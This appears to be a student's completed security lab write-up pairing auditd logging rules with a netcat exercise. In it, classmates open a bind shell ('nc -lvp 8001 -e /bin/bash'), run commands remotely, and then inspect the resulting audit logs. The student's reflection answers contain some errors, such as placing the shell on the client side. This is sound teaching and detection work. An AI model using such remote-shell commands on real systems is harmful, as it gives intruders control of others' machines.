_Instructions:_
_Part 1: Preparation_
_Log in to your Kali Linux VM_
_If you haven’t already done so, change your Kali hostname to kali01-<your first name>_
_Important: Check if your VM can sudo apt update. If you get  a signature verification error like the screenshot below. Run this command:_

_sudo wget https://archive.kali.org/archive-keyring.gpg -O /usr/share/keyrings/kali-archive-keyring.gpg_
_If you’re curious why check out this link: https://www.kali.org/blog/new-kali-archive-signing-key/_
_sudo apt update && sudo apt upgrade -y_





_Part 2: Installing Auditd_
_Auditd is a user-space component of the Linux Auditing System. It collects and writes audit log file records to the disk. These records can then be viewed using ausearch or aureport._
_Install auditd: sudo apt install auditd audispd-plugins      _
_Enable and start auditd. Check that it’s running:_
_sudo systemctl enable auditd      _
_sudo systemctl start auditd     _
_sudo systemctl status auditd    _

_Log out and then log back in_
_Check that logs are being written using ausearch: sudo ausearch -m USER_LOGIN -ts recent. You should be able to see the logs from you just logged in._
_-m: Lets you search for an event matching a given message type. I.e USER_LOGIN_
_-ts: Specifies how far back you want to search for logs. You can use a specific timestamp or words such as today, boot, yesterday, recent, etc. In this case we use recent, which pulls events from the last 10 minutes._
_Example:_

_The next few steps will result in your rules file looking something like this. Make sure to verify your rules against this screenshot once you have created them._

_Rule #1: We’re going to add an audit rule that logs all executions of /bin/bash_
_Auditctl rules from the command line get erased if you restart your system, so to maintain persistent rules, we are going to create a rules file. _
_sudo nano /etc/audit/rules.d/netcat-lab.rules   _
_To your file add: -a always,exit -F arch=b64 -S execve -F path=/usr/bin/bash -k bash-from-nc    _
_-a always, exit specifies that the system should always log this event when the syscall exits. _
_-F arch=b64 matches 64-bit syscalls. _
_-S bind/connect are the network syscalls we are going to be matching. _
_-k specifies the keys that we are going to use to search for these rules later._
_Rules #2 and #3: To the same file, we’re going to add two rules that logs system calls to bind and connect. _
_Bind Rule: -a always,exit -F arch=b64 -S bind -k socket-bind_
_Connect Rule: -a always,exit -F arch=b64 -S connect -k socket-connect      _
_Save file and restart audit using this command: sudo systemctl restart auditd_
_Deliverable 1: Screenshot of your rules file._
<img width="1437" height="953" alt="Screenshot 2026-09-21 183437" src="https://github.com/user-attachments/assets/ec4b192c-6152-4e8e-ab50-7f4d82c2dd88" />


_Part 3: Let’s IM on the DL_
_Bob: Take note of your IP._
_Bob: In your terminal type the command nc -lvp 8001_
_On Bob’s computer, a listener (-l) (lower case L) is started on port 8001 and anyone that connects to it will get a command prompt on Bob's computer. The -v is for verbose mode. It is always a good option, so you know what is going on as the shell is being set up._
_Eve: In your terminal type the command nc X.X.X.X 8001 . Replace X.X.X.X with Bob’s IP. _
_Eve is now connected to Bob’s computer._
_On Bob’s computer you should see a message about a connection._
_Eve: Type “Rut roh… I’m <Your First Name> in SEC250 and now I'm on your host!”_
_Bob: You should see the message from Eve._
_Deliverable 2: Screenshot of both Bob and Eve’s screen._
_Label each screenshot with the students name and whether or not you were Bob or Eve. I.e John as Eve_

Me as Eve below
<img width="770" height="388" alt="Screenshot 2026-09-21 184450" src="https://github.com/user-attachments/assets/f7413cb2-8043-4ac5-b849-85fc6519a15f" />


Gavin as Bob below
<img width="373" height="188" alt="image (3)" src="https://github.com/user-attachments/assets/1babb8c9-1ed7-409e-a82b-1da9063546d9" />


Part 4: But your computer is my computer…
Bob: Break the previous ncat session (control + c)
Bob: nc -lvp 8001 -e /bin/bash 
_Once the connection is established, the -e /bin/bash argument takes effect. The system runs the /bin/bash shell and redirects its input and output over the network connection._
_Eve: nc X.X.X.X 8001  and replace X.X.X.X with Bob’s IP._
_Eve should not see much, but is now logged into Bob's system and can type commands as if she was sitting in front of his host._
_Eve:  Run the command hostname. You should see the computer name of Bob's host._
_Deliverable 3: Bob and Eve take a screenshot of inputs and outputs_

Me as Eve below
<img width="695" height="193" alt="Screenshot 2026-09-21 184932" src="https://github.com/user-attachments/assets/46097c23-0386-44a3-9929-7676556ec678" />


_Eve: Run the ifconfig  which should display the IP address of Bob's system._
_Deliverable 4: Bob and Eve take a screenshot of inputs and outputs_

Me as Eve below
<img width="797" height="485" alt="Screenshot 2026-09-21 185010" src="https://github.com/user-attachments/assets/b7659778-7f24-4a56-b185-ced2186c079b" />


_Eve: touch FakeEvidenceHere.txt   _
_echo “password is 1337”>FakeEvidenceHere.txt     _
_Bob: Open new terminal & enter the command: cat FakeEvidenceHere.txt    _
_Deliverable 5: Bob and Eve take a screenshot of inputs and outputs_

Me as Eve below
<img width="582" height="262" alt="Screenshot 2026-09-21 185946" src="https://github.com/user-attachments/assets/3085a5e3-9b31-4594-8c4e-7b6ba06879d5" />


_Break the ncat session (control + c)_
Part 5: Switch!
Repeat all of Part 3 and Part 4 with roles switched. 
Deliverable 6-9: Same snips as deliverables 2-5 this time as the opposite role.

Me as Bob below
<img width="890" height="222" alt="Screenshot 2026-09-21 184642" src="https://github.com/user-attachments/assets/ca64975e-6034-4a7a-b0b4-c56cc0735093" />

Gavin as Eve in all photos below
<img width="371" height="81" alt="image (4)" src="https://github.com/user-attachments/assets/601ea588-c2e6-479e-9daf-2a2875741de5" />
<img width="213" height="49" alt="image (5)" src="https://github.com/user-attachments/assets/fc517a36-e16d-4905-85a2-eb8795c5f416" />
<img width="373" height="84" alt="image (6)" src="https://github.com/user-attachments/assets/7becf531-b139-4322-8b9c-27dc129eeece" />
<img width="215" height="69" alt="image (8)" src="https://github.com/user-attachments/assets/5b006d5a-6e66-4eb7-b06e-0f85f2924622" />
<img width="486" height="350" alt="image (7)" src="https://github.com/user-attachments/assets/dcdb62c7-8b67-48de-b65a-813d972a86ae" />
<img width="582" height="262" alt="Screenshot 2026-09-21 185946" src="https://github.com/user-attachments/assets/6840ea75-00b6-4ffc-be7f-0abedd2bcb4d" />


Part 6: Logs
To see the results of the rules we created we need to use ausearch.
To see the results of the /usr/bin/bash rule: sudo ausearch -k bash-from-nc -i | grep 8001
-k lets us filter events by their key and -i puts the port information into human readable values.
To see the results of the Bind rule: sudo ausearch -k socket-bind | grep 8001    
To see the results of the Connect rule: sudo ausearch -k socket-connect -i | grep 8001 
Deliverable 10: A screenshot of all three ausearch outputs like the screenshot below

<img width="859" height="481" alt="Screenshot 2026-09-21 190428" src="https://github.com/user-attachments/assets/9fef38c4-183f-44f3-91b1-d760abf3c698" />


_Part 7: Reflection_
_Deliverable 11: Answer the following questions based on your experience in this lab:_

_Explain, in your own words, how the nc -lvp 8001 listener and nc X.X.X.X 8001 client produced an interactive shell. Which side is executing the shell process in each variant?_
   One side is listening for any activity of that specific port and the other side is joining in and sending messages or interacting. The shell is being executed on the nc X.X.X.X 8001 side.

_What is the difference in behavior between nc -lvp 8001 and nc -lvp 8001 -e /bin/bash? Why does the -e option change the attacker's capabilities?_
    The -e makes it so that the /bin/bash executes after connecting, allowing for different permissions.

_Why does sending plain text (e.g., echo “password is 1337” > FakeEvidenceHere.txt) demonstrate persistence of command execution, and where is that file stored?_
    The file is stored on the victims machine because the plain text was echoed into a txt document keeping it in the system.

_How might an attacker escalate from this simple shell to long-term control? List at least three techniques (e.g., persistence mechanisms, privilege escalation, scheduling tasks)._
    Escalating privileges to gain more access to the machine, making sure that you are able to get back easily by adding in a command of some sort, continuing to connect into the machine and change it to allow you in more.

_Examine the ausearch output from your bash-from-nc rule. What specific information does the audit log capture about the bash execution? Identify at least 4 key fields (e.g., timestamp, user, process ID, parent process) and explain why each would be valuable to a security analyst._
    User is easy to find which allows you to see users on the machine. You can see the date that someone interacted with the machine h=giving crucial information on when something happened. The parent process will be right in front of the child process showing how two processes connect. Process ID's will tell you what was done on the machine. 

_Your audit rule captured the bash execution on port 8001. If an attacker used port 443 instead (HTTPS), would your current rules still detect the activity? Why or why not? How might you modify your audit rules to be more flexible?_
    They wouldn't because it is only looking out for 8001 connection and no others. You could make it include multiple ports or have it look for anything in between port certain numbers.
